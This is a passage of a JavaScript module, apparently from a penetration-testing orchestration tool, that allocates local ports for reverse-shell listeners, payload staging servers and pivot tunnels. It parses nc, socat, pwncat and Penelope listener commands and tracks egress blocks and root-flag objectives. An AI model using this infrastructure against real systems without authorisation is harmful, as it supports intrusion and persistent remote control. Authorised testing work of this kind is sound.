/*!
 * obol engine - ports.js
 * Engagement-scoped local port allocation ledger and host egress posture helpers.
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};

  var CALLBACK_POOL = ['443', '8443', '8080', '53', '4445', '4446', '4447', '4448', '4449'];
  var STAGING_POOL = ['80', '8000', '8081', '8888', '8880', '9090'];
  var QUICK_PORTS = ['80', '443', '8000', '8080', '8443', '53', '4444', '4445', '1080', '11601'];
  var DEFAULT_LPORT = '443';
  var DEFAULT_HTTP_PORT = '80';
  var DEFAULT_SOCKS_PORT = '1080';
  var DEFAULT_LIGOLO_PORT = '11601';
  var DEFAULT_CHISEL_PORT = '8080';
  var FRESH_ARSENAL_MS = 10 * 60 * 1000;

  function cleanPort(val) {
    var n = parseInt(String(val == null ? '' : val).trim(), 10);
    return (!isNaN(n) && n >= 1 && n <= 65535) ? String(n) : '';
  }

  function toTsMs(ts) {
    var n = Number(ts || 0);
    if (!(n > 0) || !isFinite(n)) return 0;
    return n < 1e12 ? Math.round(n * 1000) : n;
  }

  function releaseTimestamp(p, port) {
    var pt = cleanPort(port);
    if (!p || !pt) return 0;
    var clr = (p.clearedPorts && p.clearedPorts[pt]) ? toTsMs(p.clearedPorts[pt]) : 0;
    var man = (p.manualReleaseAt && p.manualReleaseAt[pt]) ? toTsMs(p.manualReleaseAt[pt]) : 0;
    var cls = (p.closedPorts && p.closedPorts[pt]) ? toTsMs(p.closedPorts[pt].closedAt || p.closedPorts[pt].manualReleaseAt || 0) : 0;
    return Math.max(clr, man, cls);
  }

  function defaultPortsState() {
    return {
      schema: 1,
      entries: {},
      clearedPorts: {},
      manualReleaseAt: {},
      closedPorts: {},
      targetLports: {},
      defaultLport: '',
      pinnedStagingPort: '',
      lastAutoRotatedPort: '',
      preferInBandGlobal: false,
      preferInBandByTarget: {},
      transferModeByTarget: {},
      forwards: {},
      lastSsSyncAt: 0
    };
  }

  function ensure(eng) {
    if (!eng || typeof eng !== 'object') return defaultPortsState();
    var p = eng.ports;
    if (!p || typeof p !== 'object') {
      p = defaultPortsState();
      eng.ports = p;
      return p;
    }
    p.schema = 1;
    if (!p.entries || typeof p.entries !== 'object') p.entries = {};
    if (!p.clearedPorts || typeof p.clearedPorts !== 'object') p.clearedPorts = {};
    if (!p.manualReleaseAt || typeof p.manualReleaseAt !== 'object') p.manualReleaseAt = {};
    if (!p.closedPorts || typeof p.closedPorts !== 'object') p.closedPorts = {};
    if (!p.targetLports || typeof p.targetLports !== 'object') p.targetLports = {};
    if (!p.forwards || typeof p.forwards !== 'object') p.forwards = {};
    if (typeof p.defaultLport !== 'string') p.defaultLport = cleanPort(p.defaultLport);
    if (typeof p.pinnedStagingPort !== 'string') p.pinnedStagingPort = cleanPort(p.pinnedStagingPort);
    if (typeof p.lastAutoRotatedPort !== 'string') p.lastAutoRotatedPort = cleanPort(p.lastAutoRotatedPort);
    p.preferInBandGlobal = Boolean(p.preferInBandGlobal);
    if (!p.preferInBandByTarget || typeof p.preferInBandByTarget !== 'object') p.preferInBandByTarget = {};
    if (!p.transferModeByTarget || typeof p.transferModeByTarget !== 'object') p.transferModeByTarget = {};
    p.lastSsSyncAt = Number(p.lastSsSyncAt || 0);

    var eKeys = Object.keys(p.entries);
    for (var ei = 0; ei < eKeys.length; ei++) {
      var rawKey = eKeys[ei];
      var normKey = cleanPort(rawKey);
      var ent = p.entries[rawKey];
      if (!normKey || !ent || typeof ent !== 'object') {
        delete p.entries[rawKey];
        continue;
      }
      if (normKey !== rawKey) {
        if (!p.entries[normKey]) p.entries[normKey] = ent;
        delete p.entries[rawKey];
      }
      ent.port = normKey;
      var entRelAt = toTsMs(ent.closedAt || ent.manualReleaseAt || 0);
      if (ent.status === 'closed' || ent.status === 'free' || entRelAt > 0) {
        var cTs = entRelAt || Date.now();
        if (toTsMs(p.clearedPorts[normKey]) < cTs) p.clearedPorts[normKey] = cTs;
        if (toTsMs(p.manualReleaseAt[normKey]) < cTs) p.manualReleaseAt[normKey] = cTs;
        p.closedPorts[normKey] = {
          port: normKey,
          status: 'closed',
          closedAt: cTs,
          manualReleaseAt: cTs,
          role: ent.role || '',
          tool: ent.tool || '',
          target: ent.target || ''
        };
        delete p.entries[normKey];
        continue;
      }
      var relTs = releaseTimestamp(p, normKey);
      if (relTs > 0) {
        var entTs = toTsMs(ent.lastVerifiedAt || ent.startedAt || 0);
        if (!entTs || entTs <= relTs) {
          delete p.entries[normKey];
        }
      }
    }
    return p;
  }

  function cacheKey(eng, targetIp) {
    if (!eng || !eng.ports) return 'p0';
    var p = ensure(eng);
    var keys = Object.keys(p.entries).sort();
    var clrKeys = Object.keys(p.clearedPorts).sort();
    var manKeys = Object.keys(p.manualReleaseAt).sort();
    var fwdKeys = Object.keys(p.forwards).sort();
    var parts = [
      p.defaultLport || '-',
      p.pinnedStagingPort || '-',
      p.lastAutoRotatedPort || '-',
      p.preferInBandGlobal ? '1' : '0',
      targetIp && p.preferInBandByTarget[targetIp] ? '1' : '0',
      targetIp && p.transferModeByTarget[targetIp] ? p.transferModeByTarget[targetIp] : '-'
    ];
    if (targetIp && p.targetLports[targetIp]) {
      var tl = p.targetLports[targetIp];
      parts.push((tl.port || '') + (tl.pinned ? '!' : ''));
    }
    for (var i = 0; i < keys.length; i++) {
      var k = keys[i], e = p.entries[k] || {};
      parts.push(k + ':' + (e.status || '') + ':' + (e.role || '') + ':' + (e.tool || '') + ':' + (e.target || '') + ':' + (e.protected ? 'P' : 'U') + ':' + (e.reclaimable ? 'R' : '') + ':' + (e.servesArsenal ? 'A' : '') + ':' + (e.sessionCount || 0) + '/' + (e.maxSessions || 0) + ':' + (e.lastVerifiedAt ? Math.floor(e.lastVerifiedAt / 60000) : '0'));
    }
    for (var ci = 0; ci < clrKeys.length; ci++) {
      var ck = clrKeys[ci];
      parts.push('C' + ck + ':' + (p.clearedPorts[ck] || 0));
    }
    for (var mi = 0; mi < manKeys.length; mi++) {
      var mk = manKeys[mi];
      parts.push('M' + mk + ':' + (p.manualReleaseAt[mk] || 0));
    }
    for (var fi = 0; fi < fwdKeys.length; fi++) {
      var fk = fwdKeys[fi], fe = p.forwards[fk] || {};
      parts.push('F' + fk + '->' + (fe.target || '') + ':' + (fe.remotePort || ''));
    }
    return parts.join('|');
  }

  function supportedFacts(factsInput, targetIp) {
    var list = !factsInput ? [] : (Array.isArray(factsInput) ? factsInput : (factsInput.facts || []));
    var tScope = targetIp ? ('host:' + targetIp) : '';
    var out = [];
    for (var i = 0; i < list.length; i++) {
      var f = list[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      if (tScope && f.scope && f.scope.indexOf('host:') === 0 && f.scope !== 'host:target' && f.scope !== tScope) continue;
      out.push(f);
    }
    return out;
  }

  function extractEgressInfo(factsInput, targetIp) {
    var list = supportedFacts(factsInput, targetIp);
    var allowedSet = null;
    var allTcpBlocked = false;
    var hasEgressBlocker = false;
    var blockedPorts = {};
    var inboundBlocked = [];
    var fwProfile = null;
    for (var i = 0; i < list.length; i++) {
      var f = list[i], k = f.kind || '', v = f.value || {};
      if (k === 'host.firewall_state') fwProfile = v;
      if (k === 'host.firewall_inbound_blocked') {
        var ib = Array.isArray(v.ports) ? v.ports : (v.port ? [v.port] : []);
        for (var j = 0; j < ib.length; j++) {
          var ipn = cleanPort(ib[j]);
          if (ipn && inboundBlocked.indexOf(ipn) < 0) inboundBlocked.push(ipn);
        }
      }
      if (k === 'egress.allowed_ports') {
        var ap = Array.isArray(v.ports) ? v.ports : [];
        if (!allowedSet) allowedSet = {};
        for (var a = 0; a < ap.length; a++) {
          var apn = cleanPort(ap[a]);
          if (apn) allowedSet[apn] = true;
        }
      }
      if (k === 'egress.restricted') {
        if (v.allTcpBlocked || v.all_tcp_blocked || v.zeroOutbound || v.zero_outbound || v.noEgress || v.no_egress ||
            (typeof f.value === 'string' && /(?:all.*blocked|no.*egress|zero.*outbound|egress_none)/i.test(f.value)) ||
            (v.reason && /(?:all.*blocked|no.*egress|zero.*outbound|egress_none)/i.test(String(v.reason)))) {
          allTcpBlocked = true;
        }
        var bp = Array.isArray(v.blockedPorts) ? v.blockedPorts : (Array.isArray(v.blocked_ports) ? v.blocked_ports : []);
        for (var b = 0; b < bp.length; b++) {
          var bpn = cleanPort(bp[b]);
          if (bpn) blockedPorts[bpn] = true;
        }
      }
      if (k === 'blocker.egress_blocked') {
        hasEgressBlocker = true;
        var fpn = cleanPort(v.port);
        if (fpn) blockedPorts[fpn] = true;
      }
    }
    var allowedPorts = allowedSet ? Object.keys(allowedSet).filter(function (pt) { return !blockedPorts[pt]; }) : null;
    if (allowedPorts && allowedPorts.length === 0) allTcpBlocked = true;
    return {
      allowedPorts: allowedPorts,
      allowedMap: allowedSet,
      blockedPorts: blockedPorts,
      allTcpBlocked: allTcpBlocked,
      hasEgressBlocker: hasEgressBlocker,
      inboundBlocked: inboundBlocked,
      fwProfile: fwProfile
    };
  }

  function collectRootFlagTargets(eng, factsInput) {
    var map = {};
    function scan(arr) {
      if (!Array.isArray(arr)) return;
      for (var i = 0; i < arr.length; i++) {
        var f = arr[i];
        if (!f || f.state === 'refuted' || f.kind !== 'objective.root_flag') continue;
        var sc = String(f.scope || '');
        if (sc.indexOf('host:') === 0) {
          var tip = sc.slice(5).trim();
          if (tip && tip !== 'target') map[tip] = true;
        }
        var fv = f.value || {};
        if (typeof fv.host === 'string' && fv.host.trim()) map[fv.host.trim()] = true;
        if (typeof fv.target === 'string' && fv.target.trim()) map[fv.target.trim()] = true;
      }
    }
    if (eng && Array.isArray(eng.facts)) scan(eng.facts);
    if (Array.isArray(factsInput)) scan(factsInput);
    else if (factsInput && Array.isArray(factsInput.facts)) scan(factsInput.facts);
    return map;
  }

  function reclaimRootedListeners(eng, rootTargets) {
    var p = ensure(eng);
    if (!rootTargets || typeof rootTargets !== 'object') return;
    var keys = Object.keys(p.entries);
    for (var i = 0; i < keys.length; i++) {
      var ent = p.entries[keys[i]];
      if (!ent) continue;
      if (ent.role === 'shell-listener' || ent.role === 'Shell Listener') {
        if (Array.isArray(ent.targets) && ent.targets.length > 0) {
          var liveTargets = ent.targets.filter(function (ip) { return ip && !rootTargets[ip]; });
          if (liveTargets.length > 0) {
            ent.targets = liveTargets;
            if (!ent.target || rootTargets[ent.target]) ent.target = liveTargets[liveTargets.length - 1];
            continue;
          }
        }
        if (ent.target && rootTargets[ent.target]) {
          ent.protected = false;
          ent.reclaimable = true;
        }
      }
    }
  }

  function extractListenerTool(cmd, out) {
    var scanStr = String(cmd || '') + '\n' + String(out || '');
    if (/\bpenelope\b|Session \[\d+\] spawned|Listening for reverse shells on|\[New Reverse Shell\]|\.penelope\/sessions\/|\(Penelope\)|\bTCPListener\([^)]+:\d+\)/i.test(scanStr)) return 'Penelope';
    if (/\bpwncat(?:-cs)?\b|registered new host w\/\s*db/i.test(scanStr)) return 'pwncat';
    if (/\bsocat\b/i.test(scanStr)) return 'socat';
    if (/\b(?:nc|ncat|netcat)(?:\.traditional)?\b|Ncat:\s*Connection/i.test(scanStr)) return 'nc';
    return 'Shell Listener';
  }

  function formatFriendlyHostName(rawName) {
    var s = String(rawName == null ? '' : rawName).trim().replace(/^['"\[\s]+|['"\]\s.]+$/g, '').replace(/\$$/, '');
    if (!s) return '';
    s = s.split('.')[0].trim();
    if (!s || s.length > 64) return '';
    if (/^\d{1,3}(?:\.\d{1,3}){3}$/.test(s)) return '';
    if (!/^[A-Za-z0-9][A-Za-z0-9_-]{0,63}$/.test(s)) return '';
    if (/^(?:localhost|ip6-localhost|kali|parrot|pentoo|blackarch|commando|exegol|slingshot|attacker|pwnbox|workgroup|mshome|unknown|none|null|target)$/i.test(s)) return '';
    if (/^[A-Za-z]+$/.test(s)) {
      if (s === s.toLowerCase() || s === s.toUpperCase()) {
        return s.charAt(0).toUpperCase() + s.slice(1).toLowerCase();
      }
      return s;
    }
    if (/[A-Z]/.test(s)) return s;
    if (/^[a-z]{1,4}\d{1,3}$/.test(s)) return s.toUpperCase();
    return s.charAt(0).toUpperCase() + s.slice(1);
  }

  function resolveTargetDisplay(eng, factsInput, targetIp) {
    var ip = String(targetIp || '').trim();
    if (!ip) return { targetIp: '', hostName: '', shortLabel: '', fullLabel: '' };
    var hostName = '';
    function tryCandidate(raw) {
      if (hostName || raw == null) return;
      var fmt = formatFriendlyHostName(raw);
      if (fmt) hostName = fmt;
    }

    var tList = [];
    if (eng && Array.isArray(eng.targets)) tList = tList.concat(eng.targets);
    if (OBOL.store && Array.isArray(OBOL.store.targets)) tList = tList.concat(OBOL.store.targets);
    else if (OBOL.store && typeof OBOL.store.targets === 'function') {
      try {
        var stRes = OBOL.store.targets();
        if (Array.isArray(stRes)) tList = tList.concat(stRes);
      } catch (_e) {}
    }

    var rawFacts = [];
    if (eng && Array.isArray(eng.facts)) rawFacts = rawFacts.concat(eng.facts);
    if (Array.isArray(factsInput)) rawFacts = rawFacts.concat(factsInput);
    else if (factsInput && Array.isArray(factsInput.facts)) rawFacts = rawFacts.concat(factsInput.facts);

    var tScope = 'host:' + ip;
    var scopedFacts = [];
    for (var fi = 0; fi < rawFacts.length; fi++) {
      var f = rawFacts[fi];
      if (!f || (f.state && f.state !== 'supported')) continue;
      var sc = String(f.scope || '');
      var fv = f.value || {};
      var matchesTarget = (sc === tScope) || (fv && (fv.ip === ip || fv.host === ip || fv.target === ip));
      if (matchesTarget) scopedFacts.push(f);
    }

    // 1. Explicit host.hostname facts scoped to this target
    for (var i1 = 0; i1 < scopedFacts.length && !hostName; i1++) {
      if (scopedFacts[i1].kind === 'host.hostname') {
        var v1 = scopedFacts[i1].value;
        if (typeof v1 === 'string') tryCandidate(v1);
        else if (v1) {
          tryCandidate(v1.hostname);
          tryCandidate(v1.name);
        }
      }
    }
    // 2. Engagement target metadata
    for (var ti = 0; ti < tList.length && !hostName; ti++) {
      var tg = tList[ti];
      if (!tg || (tg.ip !== ip && tg.id !== ip && tg.host !== ip)) continue;
      tryCandidate(tg.hostname);
      tryCandidate(tg.name);
      tryCandidate(tg.fqdn);
      tryCandidate(tg.label);
    }
    // 3. host.fqdn, ad.computer, service.smb, host.workgroup computer fields
    var fallbackKinds = ['host.fqdn', 'ad.computer', 'service.smb', 'smb.os_discovery', 'host.workgroup'];
    for (var ki = 0; ki < fallbackKinds.length && !hostName; ki++) {
      var wantKind = fallbackKinds[ki];
      for (var i2 = 0; i2 < scopedFacts.length && !hostName; i2++) {
        if (scopedFacts[i2].kind !== wantKind) continue;
        var v2 = scopedFacts[i2].value;
        if (typeof v2 === 'string') {
          if (wantKind !== 'host.workgroup') tryCandidate(v2);
        } else if (v2) {
          tryCandidate(v2.computer);
          tryCandidate(v2.netbios);
          tryCandidate(v2.hostname);
          tryCandidate(v2.name);
          tryCandidate(v2.cn);
          tryCandidate(v2.sAMAccountName);
          tryCandidate(v2.server);
          tryCandidate(v2.dnsHostName);
          tryCandidate(v2.fqdn);
        }
      }
    }
    if (!hostName && !/^\d{1,3}(?:\.\d{1,3}){3}$/.test(ip)) {
      tryCandidate(ip);
    }

    var shortLabel = hostName;
    var fullLabel = hostName ? (hostName + ' (' + ip + ')') : ip;
    if (!shortLabel) {
      var ipM = /^\d{1,3}\.\d{1,3}\.\d{1,3}\.(\d{1,3})$/.exec(ip);
      shortLabel = ipM ? ('.' + ipM[1]) : ip;
      fullLabel = ip;
    }
    return {
      targetIp: ip,
      hostName: hostName,
      shortLabel: shortLabel,
      fullLabel: fullLabel
    };
  }

  function inferToolFromEntry(ent, role, fallbackTool) {
    if (fallbackTool) return String(fallbackTool);
    var owner = String((ent && ent.owner) || '');
    var label = String((ent && ent.label) || '');
    var subRole = String((ent && ent.subRole) || '');
    var status = String((ent && ent.status) || '');
    if (role === 'pivot-tunnel' || role === 'Pivot Relay') {
      var pText = subRole + ' ' + owner + ' ' + label;
      if (/chisel/i.test(pText)) return 'Chisel';
      if (/socks/i.test(pText)) return 'SOCKS5';
      if (/ssh/i.test(pText)) return 'SSH';
      if (/ligolo/i.test(pText)) return 'Ligolo';
      return 'Pivot Relay';
    }
    if (role === 'ligolo_webui') return 'Ligolo';
    if (role === 'port-forward') return owner || 'Port Forward';
    if (role === 'http-staging' || role === 'HTTP Server') {
      if (status === 'conflict') return (owner && !/external \/ busy/i.test(owner)) ? owner : 'Local Process';
      return 'HTTP Server';
    }
    if (role === 'shell-listener' || role === 'Shell Listener') {
      return extractListenerTool(owner, label);
    }
    return owner || label || role || 'Local Process';
  }

  function extractPenelopeMaxSessions(cmd) {
    var c = String(cmd || '');
    if (!/\bpenelope\b/i.test(c)) return 0;
    var m = /(?:^|\s)(?:--max-sessions|-ms)(?:=|\s+)(\d+)\b/i.exec(c);
    if (m && m[1]) {
      var n = parseInt(m[1], 10);
      if (n > 0) return n;
    }
    return 5;
  }

  function extractPenelopeSessions(out) {
    var o = String(out || '');
    if (!o) return { hasTable: false, count: 0, diedCount: 0 };
    var tableRows = 0;
    var lines = o.split(/\r?\n/);
    for (var i = 0; i < lines.length; i++) {
      if (/\|\s*(?:Raw|Pty)\s*\|/i.test(lines[i])) tableRows++;
    }
    var seenIds = {};
    var uniqueCount = 0;
    var sidRe = /\bSession ID\s*[<[](\d+)[>\]]|\bInteracting with session\s*\[(\d+)\]|\bSession\s*\[(\d+)\]\s+spawned\b/gi;
    var sm;
    while ((sm = sidRe.exec(o)) !== null) {
      var sid = sm[1] || sm[2] || sm[3];
      if (sid && !seenIds[sid]) {
        seenIds[sid] = true;
        uniqueCount++;
      }
    }
    if (!uniqueCount) {
      var newRe = /\[New Reverse Shell\]/gi;
      while (newRe.exec(o) !== null) uniqueCount++;
    }
    var diedIds = {};
    var diedCount = 0;
    var diedRe = /\b(?:Session\s*\[(\d+)\]\s*(?:died|closed)|Closing session\b[^\r\n]*?(?:\[(\d+)\])?)/gi;
    var dm;
    while ((dm = diedRe.exec(o)) !== null) {
      var did = dm[1] || dm[2];
      if (did) {
        if (!diedIds[did]) {
          diedIds[did] = true;
          diedCount++;
        }
      } else {
        diedCount++;
      }
    }
    if (tableRows > 0) {
      return { hasTable: true, count: tableRows, diedCount: diedCount };
    }
    return { hasTable: false, count: Math.max(0, uniqueCount - diedCount), rawNew: uniqueCount, diedCount: diedCount };
  }

  function penelopeCapStatus(ent) {
    if (!ent) return { isPenelope: false, count: 0, max: 0, saturated: false, nearCap: false };
    var role = String(ent.role || '');
    if (role !== 'shell-listener' && role !== 'Shell Listener') {
      return { isPenelope: false, count: 0, max: 0, saturated: false, nearCap: false };
    }
    var tool = String(ent.tool || '');
    var isPen = tool === 'Penelope' || /\bpenelope\b/i.test(String(ent.owner || '') + ' ' + String(ent.label || ''));
    if (!isPen) return { isPenelope: false, count: 0, max: 0, saturated: false, nearCap: false };
    var max = Number(ent.maxSessions) > 0 ? Number(ent.maxSessions) : 5;
    var count = Number(ent.sessionCount) > 0 ? Number(ent.sessionCount) : 0;
    var saturated = count >= max;
    var nearCap = !saturated && max <= 5 && count >= Math.max(4, max - 1);
    return { isPenelope: true, count: count, max: max, saturated: saturated, nearCap: nearCap };
  }

  function describePortOwner(eng, factsInput, port, opts) {
    opts = opts || {};
    var pt = cleanPort(port);
    var p = eng && eng.ports ? ensure(eng) : null;
    var ent = (p && p.entries && pt) ? p.entries[pt] : null;
    if (ent && (ent.status === 'free' || ent.status === 'closed')) ent = null;
    var releasedAt = (p && pt) ? releaseTimestamp(p, pt) : 0;
    var fbRaw = opts.fallbackOwner || null;
    var fbAt = fbRaw ? toTsMs(fbRaw.at) : 0;
    var fb = (!ent && fbRaw && (!releasedAt || (fbAt && fbAt > releasedAt))) ? fbRaw : null;

    if (!ent && !fb) {
      return {
        port: pt,
        occupied: false,
        lingering: false,
        protected: false,
        reusableArsenal: false,
        reusablePenelope: false,
        sameTargetPenelope: false,
        penelopeSaturated: false,
        penelopeNearCap: false,
        sessionCount: 0,
        maxSessions: 0,
        role: '',
        tool: '',
        targetIp: '',
        hostName: '',
        shortHost: '',
        fullHost: '',
        pillTag: '',
        tooltip: '',
        callout: ''
      };
    }

    var role = String((ent && ent.role) || (fb && fb.role) || '');
    var status = String((ent && ent.status) || (fb && fb.status) || 'in_use');
    var targetIp = String((ent && ent.target) || (fb && fb.target) || '').trim();
    var servesArsenal = Boolean(ent ? ent.servesArsenal : (fb && fb.servesArsenal));
    var rootTargets = collectRootFlagTargets(eng, factsInput);
    var isShellListener = (role === 'shell-listener' || role === 'Shell Listener');
    var lingering = ent
      ? Boolean(ent.reclaimable || (isShellListener && targetIp && rootTargets[targetIp]))
      : Boolean((fb && fb.lingering) || (isShellListener && targetIp && rootTargets[targetIp]));
    var isProtected = Boolean(ent ? (ent.protected && !lingering) : (fb && fb.protected && !lingering));
    var forRole = String(opts.forRole || '').trim();
    var reusableArsenal = Boolean(forRole !== 'callback' && opts.servesArsenal && (role === 'http-staging' || role === 'HTTP Server') && servesArsenal && status !== 'conflict');
    var explicitTool = (ent && ent.tool) || (fb && fb.tool) || '';
    var tool = inferToolFromEntry(ent || fb, role, explicitTool);
    var penCap = penelopeCapStatus(ent || fb);
    var reusablePenelope = Boolean(forRole === 'callback' && isShellListener && !lingering && status !== 'conflict' && !penCap.saturated && (tool === 'Penelope' || /\bpenelope\b/i.test(String((ent && ent.owner) || (fb && fb.owner) || '') + ' ' + String((ent && ent.label) || (fb && fb.label) || ''))));
    var curTgt = String(opts.currentTarget || '').trim();
    var entTargets = (ent && Array.isArray(ent.targets)) ? ent.targets : [];
    var targetMatchesCurrent = Boolean(curTgt && (targetIp === curTgt || entTargets.indexOf(curTgt) >= 0));
    var sameTargetPenelope = Boolean(reusablePenelope && targetMatchesCurrent);
    var disp = resolveTargetDisplay(eng, factsInput, targetIp);
    var hostName = disp.hostName;
    var shortHost = disp.shortLabel;
    var fullHost = disp.fullLabel;

    var pillTag = shortHost;
    if (penCap.saturated && !lingering) {
      pillTag = 'full ' + penCap.count + '/' + penCap.max;
    } else if (penCap.nearCap && !lingering) {
      pillTag = (shortHost ? (shortHost + ' ') : '') + penCap.count + '/' + penCap.max;
    } else if (!pillTag) {
      if (role === 'pivot-tunnel' || role === 'Pivot Relay' || role === 'ligolo_webui') {
        pillTag = (tool && tool !== 'Pivot Relay') ? tool : 'Ligolo';
      } else if ((role === 'http-staging' || role === 'HTTP Server') && status !== 'conflict') {
        pillTag = 'HTTP';
      } else if (isShellListener) {
        pillTag = (tool && tool !== 'Shell Listener') ? tool : 'Shell';
      } else if (role === 'port-forward') {
        pillTag = 'Fwd';
      } else {
        pillTag = 'busy';
      }
    }

    var tooltip = '';
    if (lingering) {
      tooltip = 'Port ' + pt + ' still held by ' + tool
        + (fullHost ? (' from ' + fullHost) : '')
        + ' (completed) - exit ' + tool
        + (shortHost ? (' in your ' + shortHost + ' tab') : '')
        + ' or let Step 1 reclaim :' + pt;
    } else if (penCap.saturated) {
      tooltip = 'Port ' + pt + ' Penelope hit ' + penCap.count + '/' + penCap.max
        + ' per-host session cap (--max-sessions ' + penCap.max + ') - new callbacks will be dropped; rotate ports or restart Penelope with -ms 20';
    } else if (penCap.nearCap) {
      tooltip = 'Port ' + pt + ' Penelope holds ' + penCap.count + '/' + penCap.max
        + ' sessions (near default --max-sessions ' + penCap.max + ' cap)'
        + (fullHost ? (' on ' + fullHost) : '')
        + ' - click a spare port (:8443 / :4444) or restart with -ms 20';
    } else if (sameTargetPenelope) {
      tooltip = 'Port ' + pt + ' already running Penelope'
        + (fullHost ? (' on ' + fullHost) : '')
        + ' (multi-session reusable - new shells join as Session [2]+)';
    } else if (!reusableArsenal) {
      tooltip = 'Port ' + pt + ' in use by ' + tool
        + (fullHost ? (' on ' + fullHost) : '')
        + (isProtected ? ' (active session)' : '')
        + (reusablePenelope ? ' - click to share Penelope multi-session' : '');
    } else {
      tooltip = 'Port ' + pt + ' serving Arsenal HTTP' + (fullHost ? (' (started on ' + fullHost + ')') : '');
    }

    var targetMismatch = Boolean(curTgt && targetIp && targetIp !== curTgt && !sameTargetPenelope);
    var callout = '';
    if (lingering) {
      if (forRole !== 'callback' || targetMismatch || !curTgt || !targetIp) {
        callout = 'Port ' + pt + ' was last bound by ' + tool
          + (fullHost ? (' on ' + fullHost) : '')
          + ' (completed) - exit ' + tool
          + (shortHost ? (' in your ' + shortHost + ' tab') : '')
          + ' (or let Step 1 reclaim :' + pt + ') so '
          + (forRole === 'callback' ? 'this listener' : 'staging') + ' can bind.';
      }
    } else if (penCap.saturated) {
      callout = 'Port ' + pt + ' Penelope listener hit its ' + penCap.count + '/' + penCap.max
        + ' per-host session cap (default --max-sessions ' + penCap.max + ') and will drop new shells - rotate to a clean spare port (:8443 / :4444), or close old sessions and restart Penelope with -ms 20.';
    } else if (penCap.nearCap) {
      callout = 'Warning: Penelope on :' + pt + ' already holds ' + penCap.count + '/' + penCap.max
        + ' sessions for ' + (fullHost || 'this target')
        + ' (default --max-sessions ' + penCap.max + ' cap). Click a spare port pill above (:8443 or :4444) for an uncontested listener, or restart Penelope with -ms 20.';
    } else if (sameTargetPenelope) {
      callout = 'Penelope on :' + pt + ' is already catching shells for '
        + (fullHost || 'this target')
        + ' (multi-session) - reuse your open Penelope listener so new SYSTEM/root callbacks join as Session [2]+.';
    } else if (!reusableArsenal) {
      var isOwnStaging = (forRole === 'staging')
        && (role === 'http-staging' || role === 'HTTP Server')
        && status !== 'conflict'
        && !(servesArsenal && opts.servesArsenal === false && !targetIp)
        && !targetMismatch;
      var isOwnPreFootholdCb = (forRole === 'callback')
        && isShellListener
        && !isProtected
        && status === 'listening'
        && (!curTgt || !targetIp || targetIp === curTgt);
      if (reusablePenelope && opts.selectedAsCallback) {
        callout = 'Sharing active Penelope listener on :' + pt
          + (fullHost ? (' (currently holding ' + fullHost + ')') : '')
          + ' - Penelope catches additional hosts/escalated callbacks in new Session tabs.';
      } else if ((forRole === 'staging' && !isOwnStaging) || (forRole === 'callback' && !isOwnPreFootholdCb) || (!forRole && targetMismatch)) {
        callout = 'Port ' + pt + ' is currently in use by ' + tool
          + (fullHost ? (' on ' + fullHost) : '')
          + (reusablePenelope ? ' - click :' + pt + ' above to share Penelope multi-session, or switch ports before running.' : ' - free or switch ports before running.');
      }
    }

    return {
      port: pt,
      occupied: true,
      lingering: lingering,
      protected: isProtected,
      reusableArsenal: reusableArsenal,
      reusablePenelope: reusablePenelope,
      sameTargetPenelope: sameTargetPenelope,
      penelopeSaturated: penCap.saturated,
      penelopeNearCap: penCap.nearCap,
      sessionCount: penCap.count,
      maxSessions: penCap.max,
      role: role,
      tool: tool,
      targetIp: targetIp,
      hostName: hostName,
      shortHost: shortHost,
      fullHost: fullHost,
      pillTag: pillTag,
      tooltip: tooltip,
      callout: callout
    };
  }

  function extractListenerPort(cmd, out) {
    var o = String(out || '');
    var c = String(cmd || '');
    var m = /\b(?:Listening(?:\s+for\s+reverse\s+shells)?\s+on|bound\s+to)\s+(?:(?:\[[^\]]+\]|(?:\d{1,3}\.){3}\d{1,3}|::|\*|any)(?:\s+\([^)\r\n]*\))?(?::|\s+port\s+|\s+)|port\s+)?(\d{1,5})\b(?!\.)/i.exec(o)
      || /\bTCPListener\([^:)\r\n]+:(\d{1,5})\)/i.exec(o);
    if (m && m[1]) return cleanPort(m[1]);
    var scanStr = c + '\n' + o;
    var cm = /(?:^|[\r\n$#%>]\s*|\s)(?:sudo\s+(?:-[A-Za-z]+\s+)*)?(?:rlwrap(?:\s+-[A-Za-z]+)*\s+)?(?:penelope|pwncat(?:-cs)?)\b[^\r\n]*?(?:\s(?:-[a-z]*l[a-z]*p|-p|--port)(?:=|\s+))(\d{1,5})\b/i.exec(scanStr)
      || /(?:^|[\r\n$#%>]\s*|\s)(?:sudo\s+(?:-[A-Za-z]+\s+)*)?(?:rlwrap(?:\s+-[A-Za-z]+)*\s+)?(?:nc|ncat|netcat)(?:\.traditional)?\b[^\r\n]*?(?:-(?:[a-z]*l[a-z]*p)\s*(\d{1,5})|\s-[a-z]*l[a-z]*\b[^\r\n]*?\s-p\s*(\d{1,5})|\s--ssl\s+-lvn\s+(\d{1,5}))\b/i.exec(scanStr)
      || /\bsocat\b[^\r\n]*?\bTCP-LISTEN:(\d{1,5})\b/i.exec(scanStr);
    if (cm) return cleanPort(cm[1] || cm[2] || cm[3] || '');
    return '';
  }

  function isReusablePenelopeEntry(e, targetIp, allowCrossTargetOverride) {
    if (!e || e.status === 'free' || e.status === 'closed' || e.status === 'conflict' || e.reclaimable) return false;
    var role = String(e.role || '');
    if (role !== 'shell-listener' && role !== 'Shell Listener') return false;
    var tool = String(e.tool || '');
    if (tool !== 'Penelope' && !/\bpenelope\b/i.test(String(e.owner || '') + ' ' + String(e.label || ''))) return false;
    if (penelopeCapStatus(e).saturated) return false;
    if (allowCrossTargetOverride) return true;
    if (!targetIp) return false;
    if (e.target === targetIp) return true;
    if (Array.isArray(e.targets) && e.targets.indexOf(targetIp) >= 0) return true;
    return false;
  }

  function isPortBusyForCallback(entries, port, targetIp, isPostFoothold, allowPinnedPenelope) {
    var e = entries[port];
    if (!e || e.status === 'free' || e.status === 'closed' || e.reclaimable) return false;
    if (isReusablePenelopeEntry(e, targetIp, Boolean(allowPinnedPenelope))) return false;
    if (e.protected || e.status === 'in_use' || e.status === 'conflict' || e.status === 'reserved') return true;
    if (e.status === 'listening') {
      if (e.role === 'http-staging' || e.role === 'pivot-tunnel' || e.role === 'Pivot Relay' || e.role === 'HTTP Server') return true;
      if ((e.role === 'shell-listener' || e.role === 'Shell Listener') && targetIp && e.target === targetIp) return false;
      return true;
    }
    return false;
  }

  function isPortBusyForStaging(entries, port, wantArsenal) {
    var e = entries[port];
    if (!e || e.status === 'free' || e.status === 'closed' || e.reclaimable) return false;
